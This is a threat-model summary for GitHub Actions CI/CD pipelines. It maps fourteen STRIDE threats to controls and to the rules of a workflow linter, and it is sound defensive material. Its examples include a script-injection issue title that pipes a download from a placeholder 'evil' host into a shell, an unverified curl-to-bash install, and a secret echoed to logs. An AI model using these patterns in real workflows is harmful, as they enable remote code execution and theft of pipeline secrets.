# CI/CD threat model (summary)

Scope: GitHub Actions workflows that build, test and publish code, and the artifacts they release.
Assets: the repository, the `GITHUB_TOKEN`, the workflow's OIDC identity, repository and environment
secrets, build artifacts, their SBOMs and attestations, and release tags.

| # | Threat (STRIDE) | Example | Control | pipeguard rule |
|---|---|---|---|---|
| 1 | Tampering: compromised third-party action | Action tag repointed to secret-stealing code | SHA pinning + Dependabot | PG003, PG004 |
| 2 | Elevation: over-privileged token | Default token with write access used by a test job | `permissions: contents: read`, per-job grants | PG001, PG002 |
| 3 | Tampering: script injection | Issue title `"; curl evil \| sh #` interpolated into `run:` | Pass via `env:`, quote the variable | PG005 |
| 4 | Elevation: privileged trigger runs fork code | `pull_request_target` checks out the PR head with secrets available | Use `pull_request`; never check out PR head in privileged triggers | PG006 |
| 5 | Tampering: unverified download | `curl … \| bash` from a vendor site | Download, verify checksum or signature, then run | PG007 |
| 6 | Information disclosure: secret in logs | `echo ${{ secrets.TOKEN }}` while debugging | Pass secrets via `env:` only to the tool that needs them | PG008 |
| 7 | Information disclosure: token left on disk | Checkout persists the token in `.git/config` for later steps | `persist-credentials: false` | PG009 |
| 8 | Elevation: persistent runner compromise | Fork PR runs on a long-lived self-hosted runner | Ephemeral GitHub-hosted runners for untrusted code | PG010 |
| 9 | Tampering: vulnerable dependency added | PR adds a package with a known critical CVE | Dependency review on pull requests | (workflow) |
| 10 | Repudiation / tampering: history rewrite | Force-push removes a reviewed commit from `main` | Branch ruleset: block force pushes and deletion | (repository setting) |
| 11 | Tampering: known-vulnerable component ships | A transitive dependency with a critical CVE ends up in the release | SBOM of the installed artifact + OSV gate, fail closed (ADR 0002) | `pipeguard vulns` |
| 12 | Tampering / spoofing: release artifact replaced | A wheel on the release page is swapped after publication | Signed SLSA provenance bound to the file digest; consumers verify (ADR 0003) | (release workflow) |
| 13 | Elevation: OIDC token misused | A compromised build dependency mints the workflow's OIDC token and signs its own artifact | `id-token: write` only on the attest job, which runs no build code | PG011 |
| 14 | Repudiation: risk accepted and forgotten | A "temporary" exception for a critical CVE stays forever | Waivers need reason, owner and expiry; expired waivers block again; unused ones are reported | `pipeguard vulns` |

Residual risks: compromised maintainer accounts (mitigate with 2FA and required reviews), malicious
code inside a pinned action version (mitigate by reviewing Dependabot diffs), and anything that
static analysis of workflow files cannot see, such as scripts the workflow calls. For releases:
provenance is SLSA Build Level 2, not 3, because it is generated inside a workflow the repository
controls (ADR 0003); vulnerabilities not yet in OSV, and code not in the SBOM (vendored or native
libraries, the interpreter), are not caught by the gate.
